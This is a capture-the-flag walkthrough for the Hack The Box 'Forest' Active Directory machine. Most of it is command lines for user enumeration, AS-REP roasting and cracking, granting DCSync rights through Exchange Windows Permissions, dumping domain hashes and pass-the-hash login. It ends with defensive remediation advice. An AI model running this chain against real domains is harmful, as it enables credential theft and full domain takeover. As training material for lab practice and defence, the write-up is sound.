---
title: "Forest — Hack The Box AD Walkthrough"
description: "Complete Active Directory walkthrough of HTB Forest: unauthenticated user enumeration, AS-REP Roasting svc-alfresco, WinRM foothold, mapping Account Operators to Exchange Windows Permissions with BloodHound, granting DCSync rights, and obtaining Domain Admin."
pubDate: 2026-07-22
platform: "Hack The Box"
os: "Windows"
difficulty: "Easy"
category: "Active Directory"
order: 3
tags: ["htb", "active-directory", "as-rep-roasting", "bloodhound", "bloodyad", "dcsync", "exchange"]
---

## 1. Introduction

**Forest** demonstrates how an Active Directory environment can fall **without a single software exploit**—purely through identity hygiene and nested group privileges. Starting from zero credentials, we enumerate users, AS-REP Roast a service account, map a hidden privilege path through **Account Operators → Exchange Windows Permissions**, grant ourselves **DCSync** rights, and pull the entire domain's hashes.

A key operational lesson here is **tool flexibility**: instead of relying blindly on a single script (like PowerView), knowing Linux-side equivalents like **`bloodyAD`** keeps your workflow reliable even when EDR or AMSI blocks PowerShell scripts on Windows.

---

## 2. Complete Attack Chain

```text
Unauthenticated Attacker
          |
          v
  RPC / LDAP User Enumeration
   Target: svc-alfresco
          |
          v
  AS-REP Roasting (GetNPUsers.py)
   DONT_REQ_PREAUTH -> Hashcat -m 18200
          |
          v
  WinRM Shell (evil-winrm :5985)
   svc-alfresco (Service Accounts -> Account Operators)
          |
          v
  Create tempuser + Add to "Exchange Windows Permissions"
   Grant DCSync (WriteDacl on DC=htb,DC=local)
          |
          v
  impacket-secretsdump (DCSync)
   Administrator NTLM Hash -> Pass-the-Hash
```

---

## 3. Reconnaissance & User Enumeration

Run a full TCP scan against the target:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/forest
```

Open ports confirm a **Windows Server 2016 Domain Controller** (`FOREST.htb.local`):

```text
53/tcp    DNS
88/tcp    Kerberos
135/tcp   MSRPC
139/445   SMB
389/636   LDAP / LDAPS (Domain: htb.local)
3268/3269 Global Catalog
5985/tcp  WinRM
```

Add `htb.local` and `FOREST.htb.local` to `/etc/hosts`:

```bash
echo "<TARGET_IP> htb.local FOREST.htb.local" | sudo tee -a /etc/hosts
```

### Enumerating Domain Users (Null Session)

Check unauthenticated RPC/LDAP access using `rpcclient` or `nxc`:

```bash
rpcclient -U "" -N <TARGET_IP> -c "enumdomusers"
# Or via NetExec:
nxc smb <TARGET_IP> -u '' -p '' --users
```

This returns a clean list of domain accounts:

```text
sebastien
lucinda
andy
mark
santi
svc-alfresco
```

---

## 4. Initial Access: AS-REP Roasting `svc-alfresco`

Normally, Kerberos requires **pre-authentication**—the client proves knowledge of its password hash by encrypting a timestamp in `AS-REQ`. If an account has **`Do not require Kerberos preauthentication`** (`DONT_REQ_PREAUTH`) enabled, *anyone* can ask the KDC for an encrypted `AS-REP` blob and crack it offline.

Test the enumerated user list with Impacket's `GetNPUsers.py`:

```bash
impacket-GetNPUsers htb.local/ -usersfile users.txt -dc-ip <TARGET_IP> -format hashcat -outputfile asrep.hash
```

`svc-alfresco` returns a crackable AS-REP hash (`etype 23`, Hashcat mode **`18200`**). Crack it offline:

```bash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt -O
```

Recovered credentials:

```text
htb.local\svc-alfresco : s3rvice
```

Because **WinRM (`5985/tcp`)** is open, connect directly with `evil-winrm` and grab `user.txt`:

```bash
evil-winrm -i <TARGET_IP> -u svc-alfresco -p 's3rvice'
```

---

## 5. Privilege Escalation Path Discovery (BloodHound)

Upload and execute `SharpHound.exe` (or run `bloodhound-python` directly from Kali) to map the AD permission graph:

```bash
bloodhound-python -d htb.local -u svc-alfresco -p 's3rvice' -ns <TARGET_IP> -c All --zip
```

Import the generated JSON/ZIP into BloodHound and query **Shortest Path to Domain Admins from `svc-alfresco`**. The graph reveals a classic nested-group chain:

1. `svc-alfresco` → member of **`Service Accounts`** → nested inside **`Privileged IT Accounts`** → nested inside **`Account Operators`**.
2. **`Account Operators`** can create new domain users and add members to non-protected groups—including **`Exchange Windows Permissions`**.
3. **`Exchange Windows Permissions`** holds **`WriteDacl`** directly on the domain root object (`DC=htb,DC=local`), which lets it grant **DCSync** rights (`GetChanges` + `GetChangesAll`).

---

## 6. Exploiting Account Operators → Exchange Windows Permissions → DCSync

### Step 1: Create a Controlled Domain User & Add to Exchange Group

From your `evil-winrm` shell (or remotely using `bloodyAD`):

```powershell
net user operator1 'P@ssword123!' /add /domain
net group "Exchange Windows Permissions" operator1 /add /domain
```

### Step 2: Grant `DCSync` Rights on `DC=htb,DC=local`

You can do this either from Windows with **PowerView** or directly from Linux using **`bloodyAD`**:

**Option A — PowerView (Windows):**
```powershell
Import-Module .\PowerView.ps1
$SecPassword = ConvertTo-SecureString 'P@ssword123!' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('htb.local\operator1', $SecPassword)
Add-DomainObjectAcl -Credential $Cred -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity operator1 -Rights DCSync
```

**Option B — `bloodyAD` (Linux — clean, avoids PowerShell AMSI):**
```bash
bloodyAD --host <TARGET_IP> -d htb.local -u operator1 -p 'P@ssword123!' \
  add genericAll 'DC=htb,DC=local' operator1
```

### Step 3: Execute DCSync (`secretsdump.py`)

Now that `operator1` holds replication permissions on the domain root, pull the `Administrator` NT hash directly from the Domain Controller:

```bash
impacket-secretsdump 'htb.local/operator1:P@ssword123!'@<TARGET_IP> -just-dc-ntlm
```

---

## 7. Domain Admin Access (Pass-the-Hash)

Authenticate directly via WinRM using the dumped **Administrator** NTLM hash:

```bash
evil-winrm -i <TARGET_IP> -u Administrator -H '<ADMIN_NT_HASH>'
```

From there, read `C:\Users\Administrator\Desktop\root.txt`.

---

## 8. Key Takeaways & Defensive Remediation

1. **Enforce Kerberos Pre-Authentication**: Audit and remove `DONT_REQ_PREAUTH` across all domain accounts immediately.
2. **Harden `Account Operators` & Exchange RBAC**: Minimize membership in `Account Operators`, run Exchange in **Split Permissions** mode, and audit `WriteDacl` / `GenericAll` ACEs on the domain root (`DC=...`).
3. **Restrict Unauthenticated RPC/LDAP Enumeration**: Enforce `RestrictAnonymous` and disable unnecessary anonymous directory reads.
4. **Detect DCSync & Group Abuse**: Monitor **Event ID 4662** (directory replication GUIDs), **Event ID 4720** (new user created), and **Event ID 4728/4732** (membership additions to sensitive groups like `Exchange Windows Permissions`).
